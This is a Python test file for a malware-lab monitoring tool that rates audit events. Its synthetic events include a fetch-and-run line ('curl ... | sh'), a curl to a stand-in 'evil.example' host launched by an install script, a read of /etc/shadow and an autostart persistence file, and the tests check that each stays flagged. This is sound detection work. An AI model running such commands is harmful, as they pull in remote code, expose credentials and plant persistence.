"""Tuning round 1 (0.8.1): rules built from a Qubes tuning session. Synthetic events shaped like what it showed."""
import json
import os
import sqlite3
import time
from unittest import mock

from base import LabCase
from noxy import analysis, audit, db, ingest, sessions

SHELL = 1544                                       # the terminal's shell: started before the session


class Events:
    """Writes audit-style events straight into the session (what ingest would have stored)."""

    def __init__(self, con, sid, t0):
        self.con, self.sid, self.t, self.serial = con, sid, t0, 100

    def _add(self, **e):
        self.serial += 1
        self.t += 0.01
        e.setdefault("ts", self.t)
        self.con.execute(
            "INSERT INTO events(session_id, ts, serial, key, syscall, success, exit, pid, ppid, uid, auid, exe, comm, "
            "cmdline, cwd, dest, paths, tty, pcmd) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
            (self.sid, e["ts"], self.serial, e["key"], e.get("syscall", "execve"), e.get("success", "yes"),
             e.get("exit", "0"), e["pid"], e.get("ppid"), str(e.get("uid", 1000)), "1000", e.get("exe", ""),
             os.path.basename(e.get("exe", ""))[:15], e.get("cmdline", ""), e.get("cwd", "/home/user"),
             e.get("dest"), "[]", e.get("tty", "(none)"), e.get("pcmd")))
        return e["ts"]

    def run(self, pid, ppid, exe, cmdline, tty="(none)", pcmd=None, uid=1000, ts=None):
        kw = {"ts": ts} if ts else {}
        return self._add(key="exec", pid=pid, ppid=ppid, exe=exe, cmdline=cmdline, tty=tty, pcmd=pcmd, uid=uid, **kw)

    def conn(self, pid, ppid, exe, dest, ok=True):
        return self._add(key="net", syscall="connect", pid=pid, ppid=ppid, exe=exe, dest=dest,
                         success="yes" if ok else "no", exit="0" if ok else "-115")

    def file(self, pid, image, path):
        self.t += 0.01
        self.con.execute("INSERT INTO files(session_id, ts, pid, image, path, user) VALUES(?,?,?,?,?,?)",
                         (self.sid, self.t, pid, image, path, "user"))


class TuningCase(LabCase):
    def setUp(self):
        super().setUp()
        self.con = db.connect()
        self.sid = sessions.start(self.con, "tuning", at=self.t0 - 5)
        self.ev = Events(self.con, self.sid, self.t0)

    def tearDown(self):
        self.con.close()
        super().tearDown()

    def analyse(self):
        self.con.commit()
        x = analysis.execution(self.con, self.sid)
        procs = {}
        for p in x["processes"]:
            procs.setdefault(p["pid"], []).append(p)
        conns = {}
        for c in x["connections"]:
            conns.setdefault((c["pid"], c["dest"]), c)
        return x, procs, conns


class TypedCommandTests(TuningCase):
    def test_typed_network_tools_are_info(self):
        ev = self.ev
        ev.run(4302, SHELL, "/usr/bin/curl", "curl -sIL https://example.com", tty="pts0", pcmd="bash")
        ev.conn(4302, SHELL, "/usr/bin/curl", "172.66.147.243:443")
        ev.run(4358, SHELL, "/usr/bin/whois", "whois example.com", tty="pts0", pcmd="-bash")
        x, procs, conns = self.analyse()
        p = procs[4302][0]
        self.assertEqual((p["sev"], p["context"]), ("info", "terminal"))
        self.assertTrue(p["why"].startswith("you ran this in a terminal"))
        c = conns[(4302, "172.66.147.243:443")]
        self.assertEqual(c["sev"], "info")
        self.assertIn("from a command you ran", c["why"])
        self.assertEqual(procs[4358][0]["sev"], "info")
        self.assertFalse(x["findings"])

    def test_script_started_tools_stay_findings(self):
        ev = self.ev
        ev.run(5000, SHELL, "/usr/bin/node", "node install.js", tty="pts0", pcmd="bash")
        ev.run(5001, 5000, "/usr/bin/dash", "sh -c curl -s https://evil.example/s", tty="pts0")
        ev.run(5002, 5001, "/usr/bin/curl", "curl -s https://evil.example/s", tty="pts0")
        ev.conn(5002, 5001, "/usr/bin/curl", "93.184.215.14:443")
        x, procs, conns = self.analyse()
        self.assertEqual(procs[5000][0]["sev"], "medium", "node you typed is still worth a look")
        self.assertIn("typed in a terminal", procs[5000][0]["why"])
        self.assertEqual(procs[5002][0]["sev"], "medium")
        self.assertEqual(procs[5002][0]["context"], "")
        self.assertEqual(conns[(5002, "93.184.215.14:443")]["sev"], "high")

    def test_shell_running_a_script_is_not_interactive(self):
        self.ev.run(5100, SHELL, "/usr/bin/curl", "curl https://x.example", tty="pts0", pcmd="bash ./install.sh")
        self.ev.run(5101, SHELL, "/usr/bin/curl", "curl https://x.example", tty="(none)", pcmd="bash")
        self.ev.run(5102, 9999, "/usr/bin/curl", "curl https://x.example", tty="pts0")       # parent unknown
        x, procs, _ = self.analyse()
        for pid in (5100, 5101, 5102):
            self.assertEqual(procs[pid][0]["sev"], "medium", pid)

    def test_high_patterns_survive_typing(self):
        self.ev.run(5200, SHELL, "/usr/bin/dash", "sh -c curl -s https://x.example/i | sh", tty="pts0", pcmd="bash")
        x, procs, _ = self.analyse()
        self.assertEqual(procs[5200][0]["sev"], "high")


class ProbeTests(TuningCase):
    def test_port_zero_nat64_and_dns_are_background(self):
        ev = self.ev
        ev.run(4347, SHELL, "/usr/bin/wget", "wget -q https://example.org", tty="(none)", pcmd="node x")
        for dest in ("104.20.26.136:0", "[2606:4700:10::6814:1a88]:0", "10.139.1.1:53", "192.0.0.170:0"):
            ev.conn(4347, SHELL, "/usr/bin/wget", dest)
        ev.conn(4347, SHELL, "/usr/bin/wget", "104.20.26.136:443")
        x, _, conns = self.analyse()
        for dest in ("104.20.26.136:0", "[2606:4700:10::6814:1a88]:0", "10.139.1.1:53", "192.0.0.170:0"):
            self.assertEqual(conns[(4347, dest)]["noise"], "probe", dest)
        self.assertIsNone(conns[(4347, "104.20.26.136:443")]["noise"], "a real connection stays")
        self.assertEqual(conns[(4347, "104.20.26.136:443")]["sev"], "high")

    def test_whois_port_is_standard(self):
        self.assertIn(43, analysis.STANDARD_PORTS)


class QubesPlumbingTests(TuningCase):
    def test_hotplug_script_and_helpers(self):
        ev = self.ev
        ev.run(4615, 805, "/usr/bin/bash", "/bin/bash -- /etc/xen/scripts/vif-route-qubes online type_if=vif")
        ev.run(4619, 4615, "/usr/bin/dirname", "dirname /etc/xen/scripts/vif-route-qubes")
        ev.run(4648, 4615, "/usr/sbin/nft", "nft add element ip qubes downstream { 10.138.9.209 }")
        ev.run(4641, 4640, "/usr/bin/qubesdb-cmd", "qubesdb-read /qubes-netvm-gateway6")      # subshell parent
        ev.run(4627, 4625, "/usr/bin/grep", 'grep "^LC_"')                                     # subshell parent
        ev.run(4609, 4607, "/usr/bin/dash", "/bin/sh -e /usr/lib/udev/ifupdown-hotplug")
        ev.run(4613, 4612, "/usr/sbin/ifquery", "ifquery --allow hotplug -l vif23.0")
        ev.run(4601, 1515, "/usr/bin/python3.13", "/usr/bin/python3 /usr/bin/qubes-firewall")
        ev.run(4601, 1515, "/usr/sbin/nft", "nft -f /dev/stdin")
        x, procs, _ = self.analyse()
        for pid in (4615, 4619, 4648, 4641, 4627, 4609, 4613):
            self.assertEqual(procs[pid][0]["noise"], "qubes", pid)
        self.assertEqual(procs[4601][-1]["noise"], "qubes", "nft started by qubes-firewall")
        self.assertIn("qubes", dict(analysis.NOISE_RULES))

    def test_lookalikes_are_not_hidden(self):
        ev = self.ev
        ev.run(7000, 6990, "/usr/bin/grep", "grep secret /etc/shadow")                        # no Qubes script near
        ev.run(7001, SHELL, "/usr/sbin/nft", "nft list ruleset", tty="pts0", pcmd="bash")      # you typed it
        ev.run(7002, SHELL, "/usr/bin/qubesdb-cmd", "qubesdb-read /name", tty="pts0", pcmd="bash")
        ev.run(7003, 7002, "/usr/bin/python3", "python3 -c 'import os' /etc/xen/scripts/x")  # interpreter: never qubes
        x, procs, _ = self.analyse()
        for pid in (7000, 7001, 7002, 7003):
            self.assertNotEqual(procs[pid][0]["noise"], "qubes", pid)


class ContainerTests(TuningCase):
    def test_remnux_tools_in_the_container(self):
        ev = self.ev
        t = ev.run(4431, 4392, "/usr/bin/conmon", "/usr/bin/conmon --api-version 1 -c a5dd")
        ev.run(4435, 4432, "/usr/bin/bash", "bash", tty="pts0", ts=t + 0.5)                      # conmon's fork
        ev.run(4574, 4435, "/opt/didier-stevens/bin/python3", "/opt/didier-stevens/bin/python3 /usr/local/bin/pdfid.py --help",
               tty="pts0")
        ev.run(4458, 4455, "/usr/bin/bash", "bash /opt/ghidra/support/launch.sh bg jdk Ghidra")
        ev.run(4466, 4458, "/usr/lib/jvm/java-21-openjdk-amd64/bin/java", "java -cp /opt/ghidra/support/LaunchSupport.jar x")
        ev.run(4600, 4435, "/usr/bin/node", "node /home/remnux/files/x.js", tty="pts0")
        x, procs, _ = self.analyse()
        self.assertEqual((procs[4574][0]["sev"], procs[4574][0]["why"]), ("info", "REMnux tool in the container"))
        self.assertEqual(procs[4574][0]["context"], "terminal")
        self.assertEqual(procs[4466][0]["sev"], "info")
        self.assertEqual(procs[4466][0]["context"], "container")
        self.assertEqual(procs[4600][0]["sev"], "medium", "a sample-looking script in the container stays visible")
        self.assertFalse([f for f in x["findings"] if f["pid"] in (4574, 4466)])

    def test_subordinate_uid_means_container(self):
        self.ev.run(8000, 7999, "/usr/bin/node", "node x.js", uid=100999)
        _, procs, _ = self.analyse()
        self.assertEqual(procs[8000][0]["context"], "container")


class FileRuleTests(TuningCase):
    def test_file_rules_and_home_fix(self):
        ev = self.ev
        ev.file(4466, "/usr/lib/jvm/java-21-openjdk-amd64/bin/java", "/tmp/hsperfdata_remnux/24")
        ev.file(4384, "/usr/bin/podman", "/home/home/user/.local/share/containers/storage/db.sql-journal")
        ev.file(4365, "/usr/bin/git", "/home/home/user/cases/hw/.git/hooks/pre-push.sample")
        ev.file(4365, "/usr/bin/git", "/home/home/user/cases/hw/.git/objects/pack/tmp_pack_x")
        ev.file(4365, "/usr/bin/git", "/home/home/user/cases/hw/README")
        ev.file(4999, "/usr/bin/git", "/home/home/user/cases/hw/.git/hooks/post-checkout")
        ev.file(1593, "/usr/lib/firefox-esr/firefox-esr", "/home/home/user/.config/mozilla/firefox/p.default-esr/prefs-1.js")
        ev.file(5000, "/usr/bin/node", "/home/home/user/.config/autostart/update.desktop")
        self.con.commit()
        fc = analysis.file_creations(self.con, self.sid)
        rows = {r["path"]: r for r in fc["rows"]}
        self.assertFalse(any(p.startswith("/home/home/") for p in rows), "doubled /home fixed")
        self.assertEqual(rows["/tmp/hsperfdata_remnux/24"]["noise"], "containers")
        self.assertEqual(rows["/home/user/.local/share/containers/storage/db.sql-journal"]["noise"], "containers")
        self.assertEqual(rows["/home/user/cases/hw/.git/hooks/pre-push.sample"]["noise"], "git-internals")
        self.assertEqual(rows["/home/user/cases/hw/.git/objects/pack/tmp_pack_x"]["noise"], "git-internals")
        self.assertIsNone(rows["/home/user/cases/hw/README"]["noise"], "checked-out files stay")
        self.assertIsNone(rows["/home/user/cases/hw/.git/hooks/post-checkout"]["noise"], "a real hook stays")
        self.assertEqual(rows["/home/user/.config/mozilla/firefox/p.default-esr/prefs-1.js"]["noise"], "browser")
        self.assertEqual(rows["/home/user/.config/autostart/update.desktop"]["sev"], "high", "persistence still matches")

    def test_home_fix_leaves_real_paths(self):
        self.assertEqual(analysis.fix_home_path("/home/user/x"), "/home/user/x")
        self.assertEqual(analysis.fix_home_path("/home/home/user/x"), "/home/user/x")
        self.assertIsNone(analysis.fix_home_path(None))


class TuningSessionTests(TuningCase):
    def test_tuning_one_has_no_findings(self):
        """The shape of tuning-1 (typed tools, probes, Qubes plumbing, container tools) reads without findings."""
        ev = self.ev
        ev.run(4302, SHELL, "/usr/bin/curl", "curl -sIL https://example.com", tty="pts0", pcmd="bash")
        for d in ("10.139.1.1:53", "172.66.147.243:443", "[2606:4700:10::6814:179a]:443"):
            ev.conn(4302, SHELL, "/usr/bin/curl", d)
        ev.run(4347, SHELL, "/usr/bin/wget", "wget -q -O p.html https://example.org", tty="pts0", pcmd="bash")
        for d in ("104.20.26.136:0", "104.20.26.136:443"):
            ev.conn(4347, SHELL, "/usr/bin/wget", d)
        ev.conn(1593, 1, "/usr/lib/firefox-esr/firefox-esr", "192.0.0.171:0")
        ev.conn(1593, 1, "/usr/lib/firefox-esr/firefox-esr", "10.139.1.1:53")
        ev.run(4615, 805, "/usr/bin/bash", "/bin/bash -- /etc/xen/scripts/vif-route-qubes online type_if=vif")
        ev.run(4648, 4615, "/usr/sbin/nft", "nft add element ip qubes allowed")
        t = ev.run(4431, 4392, "/usr/bin/conmon", "/usr/bin/conmon -c a5dd")
        ev.run(4435, 4432, "/usr/bin/bash", "bash", tty="pts0", ts=t + 0.5)
        ev.run(4574, 4435, "/opt/didier-stevens/bin/python3", "/opt/didier-stevens/bin/python3 /usr/local/bin/pdfid.py -h",
               tty="pts0")
        ev.file(4466, "/usr/lib/jvm/java-21-openjdk-amd64/bin/java", "/tmp/hsperfdata_remnux/24")
        x, _, _ = self.analyse()
        self.assertEqual([f["what"] for f in x["findings"]], [])


class PlumbingTests(LabCase):
    def test_audit_reads_tty(self):
        log = self.tmp / "audit" / "audit.log"
        ts = time.time() - 60
        log.write_text(
            f'type=SYSCALL msg=audit({ts:.3f}:9): arch=c000003e syscall=59 success=yes exit=0 ppid=1544 pid=4302 '
            f'auid=1000 uid=1000 tty=pts0 ses=2 comm="curl" exe="/usr/bin/curl" key="exec"\n'
            f'type=EXECVE msg=audit({ts:.3f}:9): argc=2 a0="curl" a1="-sI"\n'
            f'type=EOE msg=audit({ts:.3f}:9): \n')
        events, _ = audit.parse([log])
        self.assertEqual(events[0]["tty"], "pts0")

    def test_parent_cmdline_from_proc(self):
        proc = self.tmp / "proc"
        (proc / "1544").mkdir(parents=True)
        (proc / "1544" / "cmdline").write_bytes(b"bash\x00")
        saved = ingest.PROC
        ingest.PROC = proc
        try:
            out = ingest.parent_cmdlines([{"key": "exec", "pid": 4302, "ppid": 1544},
                                          {"key": "exec", "pid": 4303, "ppid": 4302},
                                          {"key": "exec", "pid": 4304, "ppid": 77}])
        finally:
            ingest.PROC = saved
        self.assertEqual(out, {1544: "bash"}, "known parents and vanished ones are skipped")

    def test_refresh_fills_terminal_on_old_rows(self):
        con = db.connect()
        sid = sessions.start(con, "old", at=time.time() - 300)
        ts = time.time() - 60
        con.execute("INSERT INTO events(session_id, ts, serial, key, pid, ppid, cmdline) VALUES(?,?,?,?,?,?,?)",
                    (sid, round(ts, 3), 9, "exec", 4302, 1544, "curl -sI"))
        con.commit()
        (self.tmp / "audit" / "audit.log").write_text(
            f'type=SYSCALL msg=audit({ts:.3f}:9): arch=c000003e syscall=59 success=yes exit=0 ppid=1544 pid=4302 '
            f'auid=1000 uid=1000 tty=pts0 comm="curl" exe="/usr/bin/curl" key="exec"\n'
            f'type=EXECVE msg=audit({ts:.3f}:9): argc=2 a0="curl" a1="-sI"\n')
        ingest.ingest_audit(con, sessions.get(con, sid))
        con.commit()
        self.assertEqual(con.execute("SELECT tty FROM events WHERE session_id=?", (sid,)).fetchone()[0], "pts0")
        con.close()

    def test_schema_1_database_is_migrated(self):
        p = db.path()
        for ext in ("", "-wal", "-shm"):
            (p.parent / (p.name + ext)).unlink(missing_ok=True)
        con = sqlite3.connect(p)
        con.executescript("CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT); INSERT INTO meta VALUES('schema','1');"
                          "CREATE TABLE events (id INTEGER PRIMARY KEY, session_id INTEGER NOT NULL, ts REAL NOT NULL, "
                          "serial INTEGER NOT NULL, key TEXT, syscall TEXT, success TEXT, exit TEXT, pid INTEGER, "
                          "ppid INTEGER, uid TEXT, auid TEXT, exe TEXT, comm TEXT, cmdline TEXT, cwd TEXT, dest TEXT, "
                          "paths TEXT, UNIQUE(session_id, ts, serial));")
        con.commit()
        con.close()
        db.init()
        con = db.connect()
        cols = {r[1] for r in con.execute("PRAGMA table_info(events)")}
        self.assertTrue({"tty", "pcmd"} <= cols)
        self.assertEqual(db.get_meta(con, "schema"), str(db.SCHEMA_VERSION))
        con.close()
        db.init()                                                   # idempotent


class UserColumnTests(TuningCase):
    def setUp(self):
        super().setUp()
        self._ucol = (analysis.SUBUID, dict(analysis._users))
        analysis._users.clear()
        analysis.SUBUID = self.tmp / "subuid"
        analysis.SUBUID.write_text("user:100000:65536\n")

    def tearDown(self):
        analysis.SUBUID = self._ucol[0]
        analysis._users.clear()
        analysis._users.update(self._ucol[1])
        super().tearDown()

    def test_names_sudo_and_container(self):
        names = {0: "root", 1000: "user"}

        def fake(uid):
            if uid in names:
                return mock.Mock(pw_name=names[uid])
            raise KeyError(uid)
        with mock.patch("pwd.getpwuid", side_effect=fake):
            self.assertEqual(analysis.who({"uid": "1000", "auid": "1000"}), "user")
            self.assertEqual(analysis.who({"uid": "0", "auid": "1000"}), "root (by user)", "sudo")
            self.assertEqual(analysis.who({"uid": "0", "auid": "4294967295"}), "root", "a service: no login")
            self.assertEqual(analysis.who({"uid": "100999", "auid": "1000"}), "container uid 1000")
            self.assertEqual(analysis.who({"uid": "4242", "auid": ""}), "uid 4242")
            self.assertEqual(analysis.user_name(None), "")

    def test_rows_carry_the_user(self):
        with mock.patch("pwd.getpwuid", return_value=mock.Mock(pw_name="user")):
            self.ev.run(4302, SHELL, "/usr/bin/curl", "curl -sI https://example.com", tty="pts0", pcmd="bash")
            self.ev.conn(4302, SHELL, "/usr/bin/curl", "93.184.215.14:443")
            x, procs, conns = self.analyse()
        self.assertEqual(procs[4302][0]["user"], "user")
        self.assertEqual(conns[(4302, "93.184.215.14:443")]["user"], "user")
